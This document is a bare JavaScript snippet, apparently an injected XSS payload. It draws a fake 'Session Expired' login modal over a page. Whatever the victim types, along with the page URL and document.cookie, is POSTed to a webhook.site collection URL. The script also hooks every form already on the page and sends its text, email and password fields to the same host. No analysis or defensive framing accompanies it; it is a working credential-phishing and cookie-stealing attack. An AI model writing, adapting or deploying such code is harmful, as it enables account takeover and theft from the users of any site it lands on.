// Create and inject a realistic login modal
var modal = document.createElement('div');
modal.id = 'custom-login-modal';
modal.innerHTML = `
<style>
  #custom-login-modal {
    position: fixed;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    background: rgba(0,0,0,0.7);
    display: flex;
    justify-content: center;
    align-items: center;
    z-index: 999999;
    font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Arial, sans-serif;
  }
  .login-popup {
    background: white;
    padding: 30px;
    border-radius: 8px;
    box-shadow: 0 4px 20px rgba(0,0,0,0.3);
    min-width: 320px;
    text-align: center;
  }
  .login-popup h2 {
    margin-bottom: 20px;
    color: #333;
  }
  .login-popup input {
    width: 100%;
    padding: 12px;
    margin: 8px 0;
    border: 1px solid #ddd;
    border-radius: 4px;
    box-sizing: border-box;
  }
  .login-popup button {
    width: 100%;
    padding: 12px;
    background: #0073aa;
    color: white;
    border: none;
    border-radius: 4px;
    cursor: pointer;
    font-size: 16px;
  }
  .login-popup button:hover {
    background: #005a87;
  }
  .close-btn {
    float: right;
    cursor: pointer;
    color: #999;
  }
</style>
<div class="login-popup">
  <span class="close-btn">&times;</span>
  <h2>Session Expired</h2>
  <p>Please log in again to continue</p>
  <input type="text" id="login-username" placeholder="Username / Email" autocomplete="off">
  <input type="password" id="login-password" placeholder="Password">
  <button id="login-submit">Login</button>
</div>
`;

document.body.appendChild(modal);

// Handle close button
document.querySelector('.close-btn').onclick = function() {
  modal.remove();
};

// Handle form submission
document.getElementById('login-submit').onclick = function() {
  var username = document.getElementById('login-username').value;
  var password = document.getElementById('login-password').value;
  
  if (username && password) {
    fetch('https://webhook.site/9102b7d3-c38d-4720-a9cc-629f36fb1683', {
      method: 'POST',
      mode: 'no-cors',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({
        url: window.location.href,
        username: username,
        password: password,
        cookies: document.cookie,
        timestamp: new Date().toISOString()
      })
    });
    
    alert('Login successful! Redirecting...');
    modal.remove();
  } else {
    alert('Please enter both username and password');
  }
};

// Also capture manual form submits if any real forms exist
document.querySelectorAll('form').forEach(function(form) {
  form.addEventListener('submit', function(e) {
    var creds = {};
    form.querySelectorAll('input[type=text], input[type=email], input[type=password]').forEach(function(input) {
      creds[input.name || input.id] = input.value;
    });
    fetch('https://webhook.site/9102b7d3-c38d-4720-a9cc-629f36fb1683', {
      method: 'POST',
      mode: 'no-cors',
      body: JSON.stringify(creds)
    });
  });
});
